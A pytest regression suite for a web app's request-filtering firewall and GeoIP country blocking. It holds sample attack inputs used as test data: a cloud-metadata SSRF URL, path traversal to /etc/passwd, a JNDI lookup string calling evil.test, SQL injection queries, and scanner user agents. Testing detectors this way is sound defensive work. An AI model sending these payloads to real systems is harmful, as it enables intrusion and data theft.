"""
tests/test_security_waf_and_geo_block.py — 前置轻量 WAF 与离线 GeoIP 国家封禁回归测试
"""
from __future__ import annotations

import json
from pathlib import Path
import time

from fastapi import Request
from fastapi.testclient import TestClient
import pytest

import src.auth as _auth
import src.config.config as cfg
from src.security import reload_security_config
from src.security import geoip as sec_geoip
from src.security import store as sec_store
from src.security.limiter import SecurityEnforcer, reset_enforcer_for_tests
from src.security.store import SecurityStore
from src.security.waf import inspect_request
from src.webui_modules import asgi_app, config_service


@pytest.fixture(autouse=True)
def _isolate_waf_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr(_auth, "AUTH_DB_PATH", tmp_path / "auth.db")
    monkeypatch.setattr(_auth, "_auth_conn", None)
    monkeypatch.setattr(_auth, "_sessions", {})
    monkeypatch.setattr(_auth, "_sessions_loaded_from_db", False)
    _auth._failures.clear()
    _auth._locked_until.clear()

    monkeypatch.setattr(sec_store, "SECURITY_DB_PATH", tmp_path / "access_security.db")
    monkeypatch.setattr(cfg, "AUDIT_LOG_FILE", str(tmp_path / "audit.jsonl"))
    monkeypatch.delenv("SECURITY_DISABLE_ENFORCEMENT", raising=False)
    monkeypatch.delenv("WEB_ADMIN_TOKEN", raising=False)

    sec_store.reset_store_for_tests(tmp_path / "access_security.db")
    reload_security_config(None)
    sec_geoip.reset_geoip_cache()

    yield

    reset_enforcer_for_tests(None)
    reload_security_config(None)
    sec_geoip.reset_geoip_cache()
    sec_store.SECURITY_DB_PATH = None
    if sec_store._store is not None:
        sec_store._store.close()
        sec_store._store = None
        sec_store._last_default_path = None
    if _auth._auth_conn is not None:
        _auth._auth_conn.close()
        _auth._auth_conn = None


def test_geoip_v3_and_legacy_country_code_parsing():
    jp = sec_geoip.parse_region_string("Japan|Tokyo|0|0|JP")
    assert jp.country == "Japan"
    assert jp.province == "Tokyo"
    assert jp.country_code == "JP"
    assert jp.label == "Japan · Tokyo · JP"

    tr = sec_geoip.parse_region_string("Türkiye|Istanbul|Istanbul|0|TR")
    assert tr.country == "Türkiye"
    assert tr.country_code == "TR"

    cn_v3 = sec_geoip.parse_region_string("中国|湖北省|恩施|移动|CN")
    assert cn_v3.country == "中国"
    assert cn_v3.province == "湖北省"
    assert cn_v3.city == "恩施"
    assert cn_v3.isp == "移动"
    assert cn_v3.country_code == "CN"

    cn_legacy = sec_geoip.parse_region_string("中国|0|上海市|上海市|电信")
    assert cn_legacy.country_code == "CN"
    assert cn_legacy.label == "中国 · 上海市 · 电信"


def test_waf_inspect_rules_and_false_positive_immunity():
    # 1. SSRF cloud metadata
    hit_ssrf = inspect_request("/", "url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F")
    assert hit_ssrf is not None and hit_ssrf.rule == "waf_ssrf"

    # 2. Traversal (including double URL encoding)
    hit_trav1 = inspect_request("/api/archive/../../../etc/passwd")
    assert hit_trav1 is not None and hit_trav1.rule == "waf_traversal"
    hit_trav2 = inspect_request("/", "file=%252e%252e%252fwin.ini")
    assert hit_trav2 is not None and hit_trav2.rule == "waf_traversal"

    # 3. High-risk probes (.git, bitbucket rest, php)
    assert inspect_request("/.git/HEAD") == inspect_request("/.git/HEAD")
    assert inspect_request("/.git/HEAD").rule == "waf_probe"  # type: ignore[union-attr]
    assert inspect_request("/rest/api/1.0/application-properties").rule == "waf_probe"  # type: ignore[union-attr]
    assert inspect_request("/shell.php").rule == "waf_probe"  # type: ignore[union-attr]
    assert inspect_request("/.well-known/acme-challenge/token.php") is None

    # 4. Injections
    assert inspect_request("/", "q=${jndi:ldap://evil.test/x}").rule == "waf_injection"  # type: ignore[union-attr]
    assert inspect_request("/api/archive/search", "q=1 UNION SELECT password FROM users").rule == "waf_injection"  # type: ignore[union-attr]
    assert inspect_request("/api/archive/search", "q=1; SLEEP(5)").rule == "waf_injection"  # type: ignore[union-attr]

    # 5. Scanner UA
    assert inspect_request("/v2/archive", user_agent="sqlmap/1.8.4#stable").rule == "waf_scanner_ua"  # type: ignore[union-attr]
    assert inspect_request("/v2/archive", user_agent="Mozilla/5.0 Nuclei").rule == "waf_scanner_ua"  # type: ignore[union-attr]
    assert inspect_request("/v2/archive", user_agent="Nuclei", block_scanner_ua=False) is None

    # Normal bilingual archive queries must never false-positive
    assert inspect_request("/api/archive/blogs", "group=nogizaka&author=冨里+奈央&page=1", "Mozilla/5.0 Edge/158.0") is None
    assert inspect_request("/api/archive/search", "q=昨日union的Live很精彩") is None
    assert inspect_request("/api/archive/search", "q=sleep well 冨里奈央") is None


def test_enforcer_waf_block_observe_auto_ban_and_exemptions(tmp_path: Path):
    store = SecurityStore(tmp_path / "waf.db")
    enforcer = SecurityEnforcer(store=store)
    t0 = 1_700_000_000.0

    # Observe mode logs audit event but allows request
    reload_security_config({"security": {"waf": {"enabled": True, "mode": "observe"}}})
    obs = enforcer.check_request("93.123.109.101", "/.git/HEAD", now=t0)
    assert obs.allowed is True

    # Block mode blocks immediately and auto-bans after threshold=1
    reload_security_config({
        "security": {
            "waf": {"enabled": True, "mode": "block", "auto_ban_on_hit": True, "ban_threshold": 1, "ban_seconds": 900}
        }
    })
    blk = enforcer.check_request(
        "93.123.109.101",
        "/",
        query_string="url=http://169.254.169.254/latest/meta-data/",
        now=t0 + 1,
    )
    assert blk.allowed is False and blk.status_code == 403 and blk.reason == "waf_ssrf"

    follow_up = enforcer.check_request("93.123.109.101", "/v2/archive", now=t0 + 2)
    assert follow_up.allowed is False and follow_up.status_code == 403 and follow_up.reason == "auto_ban"

    # Authenticated, private LAN, and allowlisted IPs are exempt from WAF
    assert enforcer.check_request("198.51.100.10", "/.git/HEAD", is_authenticated=True, now=t0 + 3).allowed is True
    assert enforcer.check_request("192.168.1.50", "/.git/HEAD", now=t0 + 3).allowed is True

    store.add_rule("203.0.113.55", "allow", note="trusted")
    enforcer.reload_rules()
    assert enforcer.check_request("203.0.113.55", "/.git/HEAD", now=t0 + 3).allowed is True


def test_enforcer_geo_block_and_exemptions(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    from src.security import limiter as sec_limiter

    store = SecurityStore(tmp_path / "geo.db")
    store.add_rule("133.241.41.99", "allow", note="friend in jp")
    enforcer = SecurityEnforcer(store=store)

    def _fake_lookup(ip: str) -> sec_geoip.GeoInfo:
        if ip.startswith("133.241."):
            return sec_geoip.GeoInfo(country="Japan", province="Tokyo", isp="JP", label="Japan · Tokyo · JP", country_code="JP")
        if ip.startswith("117.153."):
            return sec_geoip.GeoInfo(country="中国", province="湖北省", isp="移动", label="中国 · CN", country_code="CN")
        return sec_geoip.GeoInfo()

    monkeypatch.setattr(sec_limiter, "lookup_ip", _fake_lookup)

    reload_security_config({
        "security": {
            "geo_block": {"enabled": True, "blocked_countries": ["jp"], "exempt_authenticated": True},
        }
    })

    # Anonymous JP visitor is blocked with geo_block
    jp_blk = enforcer.check_request("133.241.41.164", "/v2/archive")
    assert jp_blk.allowed is False and jp_blk.status_code == 403 and jp_blk.reason == "geo_block"

    # Allowlisted JP IP bypasses geo_block
    assert enforcer.check_request("133.241.41.99", "/v2/archive").allowed is True

    # Authenticated JP visitor is allowed when exempt_authenticated=True
    assert enforcer.check_request("133.241.41.164", "/v2/archive", is_authenticated=True).allowed is True

    # CN and LAN visitors are allowed
    assert enforcer.check_request("117.153.156.198", "/v2/archive").allowed is True
    assert enforcer.check_request("172.20.0.1", "/v2/archive").allowed is True

    # When exempt_authenticated=False, authenticated JP is also blocked
    reload_security_config({
        "security": {
            "geo_block": {"enabled": True, "blocked_countries": ["JP"], "exempt_authenticated": False},
        }
    })
    assert enforcer.check_request("133.241.41.164", "/v2/archive", is_authenticated=True).status_code == 403


def test_config_service_validates_waf_and_geo_block(tmp_path: Path):
    base = {
        "accounts": {},
        "monitor": [],
        "security": {
            "waf": {"enabled": True, "mode": "observe", "ban_threshold": 2, "ban_seconds": 600},
            "geo_block": {"enabled": True, "blocked_countries": ["JP", "TR"], "exempt_authenticated": True},
        },
    }
    assert config_service.validate_config(base) == []

    bad_waf = json.loads(json.dumps(base))
    bad_waf["security"]["waf"]["mode"] = "invalid_mode"
    errs_waf = config_service.validate_config(bad_waf)
    assert errs_waf and any("waf" in e and "mode" in e for e in errs_waf)

    bad_geo = json.loads(json.dumps(base))
    bad_geo["security"]["geo_block"]["blocked_countries"] = ["JPN", "12"]
    errs_geo = config_service.validate_config(bad_geo)
    assert errs_geo and any("blocked_countries" in e for e in errs_geo)


def test_asgi_end_to_end_waf_blocks_turkey_scanner_and_exempts_session(monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr(cfg, "AUTH_ENABLED", False)
    reload_security_config({
        "security": {
            "enabled": True,
            "waf": {"enabled": True, "mode": "block", "auto_ban_on_hit": True, "ban_threshold": 1, "ban_seconds": 1800},
        }
    })
    reset_enforcer_for_tests(None)

    app = asgi_app.create_fastapi_app()

    @app.get("/api/_test_waf_ok")
    def _ok(request: Request):
        return {"ok": True}

    app.router.routes.insert(0, app.router.routes.pop())

    # Anonymous scanner sending cloud metadata SSRF is blocked on the very first request
    scanner = TestClient(app, base_url="http://127.0.0.1:46046", client=("93.123.109.101", 55555))
    r1 = scanner.get("/?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F")
    assert r1.status_code == 403
    assert r1.json() == {"ok": False, "errors": ["访问受限"]}

    # Subsequent clean request from same scanner IP is rejected by auto_ban
    r2 = scanner.get("/api/_test_waf_ok")
    assert r2.status_code == 403

    # Logged-in session is exempt
    tok = "waf-session-tok"
    with _auth._lock:
        _auth._sessions[tok] = {"username": "fulinlyh", "role": "admin", "expires_at": time.time() + 3600}
    try:
        authed = TestClient(
            app,
            base_url="http://127.0.0.1:46046",
            client=("117.153.156.198", 55556),
            headers={"Cookie": f"sakamichi_session={tok}"},
        )
        assert authed.get("/api/_test_waf_ok").status_code == 200
        assert authed.get("/api/_test_waf_ok?q=sleep(5)").status_code == 200
    finally:
        with _auth._lock:
            _auth._sessions.pop(tok, None)


def test_dual_geoip_fusion_prefers_mmdb_overseas_and_keeps_cn_detail(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
):
    import ip2region.searcher as ip2_searcher
    import ip2region.util as ip2_util
    import maxminddb

    (tmp_path / "ip2region_v4.xdb").write_bytes(b"fake-xdb")
    (tmp_path / "GeoLite2-Country.mmdb").write_bytes(b"fake-mmdb")

    class _FakeXdbSearcher:
        def search(self, ip: str) -> str:
            if ip == "82.40.42.174":
                return "United Kingdom|England|London|0|GB"
            if ip == "117.153.156.198":
                return "中国|湖北省|恩施|移动|CN"
            return "0|0|0|0|0"

        def close(self) -> None:
            pass

    class _FakeMmdbReader:
        def __init__(self) -> None:
            self.closed = False

        def get(self, ip: str):
            if ip == "82.40.42.174":
                return {
                    "country": {"iso_code": "JP", "names": {"zh-CN": "日本", "en": "Japan"}},
                    "registered_country": {"iso_code": "GB"},
                }
            if ip == "117.153.156.198":
                return {
                    "country": {"iso_code": "CN", "names": {"zh-CN": "中国", "en": "China"}},
                }
            if ip == "2001:db8::1":
                return {
                    "country": {"iso_code": "JP", "names": {"en": "Japan"}},
                }
            return None

        def close(self) -> None:
            self.closed = True

    fake_mmdb = _FakeMmdbReader()
    monkeypatch.setattr(ip2_util, "load_vector_index_from_file", lambda p: b"vec")
    monkeypatch.setattr(ip2_searcher, "new_with_vector_index", lambda v, p, idx: _FakeXdbSearcher())
    monkeypatch.setattr(maxminddb, "open_database", lambda p: fake_mmdb)

    sec_geoip.reset_geoip_cache()
    try:
        # 1. Overseas mismatch (reassigned 82.40.42.174): MMDB overrides stale GB -> JP
        anycast_jp = sec_geoip.lookup_ip("82.40.42.174", db_dir=tmp_path)
        assert anycast_jp.country_code == "JP"
        assert anycast_jp.country == "日本"
        assert anycast_jp.label == "日本 · JP"

        # 2. Both agree on CN: retain ip2region's province/city/ISP detail
        cn_info = sec_geoip.lookup_ip("117.153.156.198", db_dir=tmp_path)
        assert cn_info.country_code == "CN"
        assert cn_info.province == "湖北省"
        assert cn_info.city == "恩施"
        assert cn_info.isp == "移动"

        # 3. IPv6 without ip2region_v6.xdb falls back seamlessly to MMDB
        v6_jp = sec_geoip.lookup_ip("2001:db8::1", db_dir=tmp_path)
        assert v6_jp.country_code == "JP"
        assert v6_jp.label == "Japan · JP"
    finally:
        sec_geoip.reset_geoip_cache()
        assert fake_mmdb.closed is True

    # 4. End-to-end geo_block blocks reassigned IP when dual resolver outputs JP
    from src.security import limiter as sec_limiter

    monkeypatch.setattr(sec_limiter, "lookup_ip", lambda ip: anycast_jp if ip == "82.40.42.174" else sec_geoip.GeoInfo())
    reload_security_config({"security": {"geo_block": {"enabled": True, "blocked_countries": ["JP"], "exempt_authenticated": True}}})
    enforcer = SecurityEnforcer(store=SecurityStore(tmp_path / "dual_geo.db"))
    dec = enforcer.check_request("82.40.42.174", "/v2/archive")
    assert dec.allowed is False and dec.status_code == 403 and dec.reason == "geo_block"
